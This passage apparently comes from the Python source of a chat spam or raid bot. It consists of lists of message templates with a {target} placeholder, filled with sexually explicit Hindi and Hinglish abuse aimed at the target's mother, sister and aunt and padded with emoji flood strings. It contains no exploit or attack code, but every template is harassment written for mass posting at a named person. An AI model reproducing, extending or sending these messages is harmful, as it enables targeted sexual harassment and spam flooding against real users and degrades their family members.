"⪻ 💘 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💝 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💖 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💗 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💓 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💞 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💕 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ ❤️‍🩹 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ ❤️‍🔥 ⪼ {target} 𝙈𝙐𝙅𝙃𝙀 𝙆𝙐𝘾𝙃 𝙉𝙄 𝙋𝘼𝙏𝘼 𝘾𝙃𝙐𝘿𝙀𝙂𝙄 𝙏𝙃𝙊 𝙏𝙀𝙍𝙄 𝙈𝘼𝘼 𝙃𝙄 𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
"⪻ 💔 ⪼ {target}  𝙏𝙚𝙧𝙞 𝙢𝙖𝙖 𝙨𝙪𝙫𝙖𝙢 𝙨𝙚 𝙘𝙝𝙪𝙙 𝙜𝙖𝙮𝙞𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯🍌𓍯𓍯 𝗧ᴍᴋᴄ 🅜🅐🅘 𝗞ᴇʟᴀ 🧃🍓",
]

nc8_TEXTS = [
    " TMKC𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫",
    "TMR𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫",
    "TBR𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫",
    " FUCKED BY DEVINE CHOD NC💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫",
    "LUND CHUS🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫",
    "NORMIE𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫💜𒐫𒐫𒐫🩷𒐫𒐫𒐫🩷𒐫𒐫𒐫💜𒐫𒐫𒐫",
]

nc9_TEXTS = [
    "[🐒] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐒]",
    "[🦁] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🦁]",
    "[🐯] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐯]",
    "[🐱] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐱]",
    "[🐶] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐶]",
    "[🐺] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐺]",
    "[🐻] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐻]",
    "[🐻‍❄️] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐻‍❄️]",
    "[🐨] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐨]",
    "[🐼] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐼]",
    "[🐹] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐹]",
    "[🦣] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🦣]",
    "[🦏] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🦏]",
    "[🐿️] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐿️]",
    "[🐣] • {{target}}  𝐓ᴇʀʏ 𝐁ʜɴ 𝐂ʜᴜᴅ 𝐆ʏɪ • [🐣]",
    "• {{target}} >> ꪀɪɪ𝘬ꪊ 𝙎𝙀 𝘾𝙃𝙐𝘿 📢🤢"
]

nc10_TEXTS = [
    "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘑𝘢𝘱𝘢𝘯🇯🇵) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘉𝘢𝘯𝘨𝘭𝘢𝘥𝘦𝘴𝘩🇧🇩) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘈𝘧𝘨𝘢𝘯𝘪𝘴𝘵𝘢𝘯🇦🇫) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘉𝘩𝘶𝘵𝘢𝘯🇧🇹) ᴍ Cʜᴅᴜɴɢᴀ ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘊𝘩𝘪𝘯𝘢🇨🇳) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘐𝘯𝘥𝘪𝘢🇮🇳) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘈𝘳𝘨𝘦𝘯𝘵𝘪𝘯𝘢🇦🇷) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘊𝘢𝘯𝘢𝘥𝘢🇨🇦) ᴍ Cʜᴅᴜɴɢᴀ", "{{target}} Tᴇʀɪ Bᴜᴀ ᴋᴏ (𝘐𝘴𝘳𝘢𝘦𝘭 🇮🇱) ᴍ Cʜᴅᴜɴɢᴀ",
"{{target}} Sᴀʏ ꪀɪɪ𝘬ꪊ Pᴀᴘᴀ Sᴏʀʀʏ 🌸",
]

TARGETSLIDE_TEXTS = [
    "𝐓ᴍᴋʙ 𝐑ɴᴅʏ ᴋᴇ 𝐋ᴀᴅᴋᴇ 😈🖕🏻😈🖕🏻😈",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐌ᴀʀ 𝐆ʏɪ ¿😆😆😆",
    "𝐀ᴀʀ 𝐒ᴀᴍᴀɴᴅᴀʀ 𝐏ᴀᴀʀ 𝐒ᴀᴍᴀɴᴅᴀʀ 𝐁ᴇᴇᴄʜ 𝐌ɪᴇ 𝐇ᴀɪ 𝐍ᴀɪʏᴀ 𝐏ʜʟᴇ 𝐓ᴇʀɪ 𝐁ʜᴇɴ चोदू 𝐁ᴀᴀᴅ 𝐌ɪᴇ चोदू 𝐌ᴀɪʏᴀ ¡! 🥰🖕🏻🥰🖕🏻🥰🖕🏻",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐇ᴜᴍᴇꜱʜᴀ 𝐌ᴜᴊʜꜱᴇ 𝐇ɪ 𝐊ʏᴜ चुडती है ¡! 😡🤬😡🤬😡",
    "𝐃ᴇᴋʜ 𝐀ᴀᴊ 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴀ 𝐍ᴀɴɢᴀ 𝐃ᴀɴᴄᴇ 𝐃ɪᴋʜᴀᴜ ! 🩰🧑🏻‍🩰",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 𝐆ᴜʟᴀʙɪ 𝐂ʜᴜᴛ 𝐌ɪᴇ 𝐌ᴜᴛ 𝐊ʀ 𝐁ʜᴀɢ 𝐉ᴀᴜɢᴀ 𝐁ꜱᴅᴋ ! 😆",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐂ʜᴏᴅɴᴇ 𝐀ʀʜᴀ 𝐇ᴜ 𝐑ᴜᴋ 𝐖ʜɪ 𝐆ᴜʟᴀᴍ ! 😾",
    "𝐓ᴇʀɪ 𝐁ʜᴇɴ 𝐊ᴇ 𝐁ᴏᴏʙɪᴇꜱ 𝐊ᴇ 𝐁ᴇᴇᴄʜ 𝐌ɪᴇ 𝐋ɴᴅ 𝐅ᴀꜱᴀ 𝐊ʀ 𝐌ᴜᴛʜ 𝐌ᴀᴀʀ 𝐃ᴜɢᴀ 𝐁ꜱᴅᴋ 😆",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 𝐂ʜᴜᴛ 𝐌ɪᴇ 𝐌ᴀɢɢɪᴇ 𝐁ɴᴀ 𝐊ʀ 𝐌ᴜᴛʜ 𝐁ʜᴀʀ 𝐃ᴜɢᴀ ! 😆",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐁ʜᴛ 𝐑ᴏᴛɪ 𝐄ʏ 𝐁ɪʟᴋᴜʟ 𝐓ᴇʀɪ 𝐓ʀʜ 𝐃ᴏɴᴏ 𝐑ɴᴅʏ 𝐑ᴏɴᴀ 𝐊ʀᴛᴇ 𝐇ᴏ 𝐄ᴡᴡ ! 😆",
    "𝐓ᴇʀɪ 𝐁ʜᴇɴ 𝐊ɪ 𝐆ᴜʟᴀʙɪ 𝐂ʜxᴛ 𝐊ᴀᴀᴛ 𝐃ᴜɢᴀ 𝐆ᴜʟᴀᴍ ! 😆",
    "𝐂ʜʟ 𝐆ᴜʟᴀᴍ ~ ꪀɪɪ𝘬ꪊ 🥀🌙 𝐊ɪ 𝐆ᴜʟᴀᴍɪ 𝐊ʀ ! 😾",
    "𝐂ʜᴜᴘ 𝐑ɴᴅʏᴋ 𝐊ᴏɴᴇ 𝐌ᴇɪɴ 𝐁ᴀɪᴛʜ 😂😂😂",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴇ भोसड़े में 𝐓ʜᴇᴀᴛᴇʀ 𝐊ʜᴏʟᴋᴇ सैयारा चाला दूंगा 🔈🔈🔥🔥🔥🔥😂😂😂🔈🔈🔈",
    "_✍🏻 𝐘ᴇ 𝐃ᴇᴋʜ 𝐒ᴄʀɪᴘᴛ 𝐋ɪᴋʜ 𝐑ᴀʜᴀ 𝐇ᴜ 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴇ 𝐁ʜᴏꜱᴅᴇ 𝐌ᴇɪɴ 😂😂😂",
    "𝐒ᴜᴀʀ 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 𝐂ʜᴜᴛ 😌😌💤💤",
    "𝐓ᴜ 𝐈ᴅ𝐑 𝐂ᴏᴍᴇʙᴀᴄ𝐊 𝐃ᴇᴛ𝐀 𝐑ᴇ𝐇 𝐆ʏ𝐀 𝐔ᴅʜ𝐑 ꪀɪɪ𝘬ꪊ 𝐓ᴇʀ𝐈 𝐌ᴀᴀ 𝐂ʜᴏᴅ 𝐆ʏ𝐀 🩷🩶🩵",
    "𝐂ʜᴏᴅɪɴɢ 𝐇ᴏ 𝐑ʜɪ 𝐇ᴀɪ 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 😬👨🏻‍💻🔥",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 𝐂ʜᴜᴛ 𝐌ᴇɪɴ 𝐋ᴏᴅᴀ 𝐃ᴀʟᴜɢᴀ 𝐁ᴇᴛᴀ 🥵💯",
    "🧐 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴀ 𝐁ʜ🤪ꜱᴅᴀ 𝐃ɪᴋʜ 𝐑ʜᴀ 𝐇ᴀɪ 😎",
    "😉🔥 𝐂ʏᴀ 😉🔥 𝐑ᴇ 😉 🔥 𝐒ᴀᴘʀɪ 😉🔥 𝐓ʀʏ 😉🔥 𝐌ᴀᴀ 😉🔥 𝐓ᴜᴊʜ 😉🔥 𝐍ᴇʜʟᴀᴛɪ 😉🔥 𝐍ʏ 😉🔥 𝐄ʏ 😉🔥 𝐂ʏᴀ 😉🔥",
    "𝐎ʏᴇ 𝐌ᴀᴅᴀʀᴄʜᴏᴅ 𝐔ᴛʜ 😤😡🥵 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴀ 𝐂ʜᴏᴅɪɴɢ 𝐓ᴇᴍ 😈👻🦶🏻",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴏ 𝐅ᴏᴏᴛʙᴀʟʟ ⚽ 𝐁ɴᴀᴋᴇ 𝐔ꜱᴋᴇ 𝐁𝐇😈𝐒𝐃𝐄 𝐏ᴇ 𝐋ᴀᴀᴛ 🦶🏻 𝐌ᴀʀᴜɴɢᴀ 🤩🔥",
    "इस मंगलवार को 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ɪ 𝐂ʜᴜᴛ 𝐊ᴀ 𝐁ʜᴀɴᴅᴀʀᴀ 𝐇ᴏɢᴀ 😈😘👌🏻",
    "𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴀ 𝐁ᴏᴏʀ 𝐁ᴇᴛᴀ 🤣🤮🔥😏🔥😂💞🌧️",
    "𝐌𝐀𝐀 𝐊𝐄 𝐋𝐎𝐃𝐄 🤮",
    "𝐏ᴇʜʟ𝐄 𝐓ᴇʀ𝐈 𝐁ᴇʜᴇ𝐍 𝐂ʜᴏᴅᴜɢ𝐀 𝐅ɪ𝐑 𝐓ᴇʀ𝐈 𝐌ᴀᴀ 😆😂😆🔥🤢😂🤍😤",
    "𝐂ʜᴜᴘ 𝐓ᴇʀɪ 𝐌ᴀᴀ 𝐊ᴀ 𝐁ʜᴏꜱᴅᴀ ♻️",
    "𝐒ᴘᴀᴍᴍᴇʀ 𝐁ᴀɴᴇɢᴀ 𝐑ᴀɴᴅɪᴋᴇ 🤢🔥",
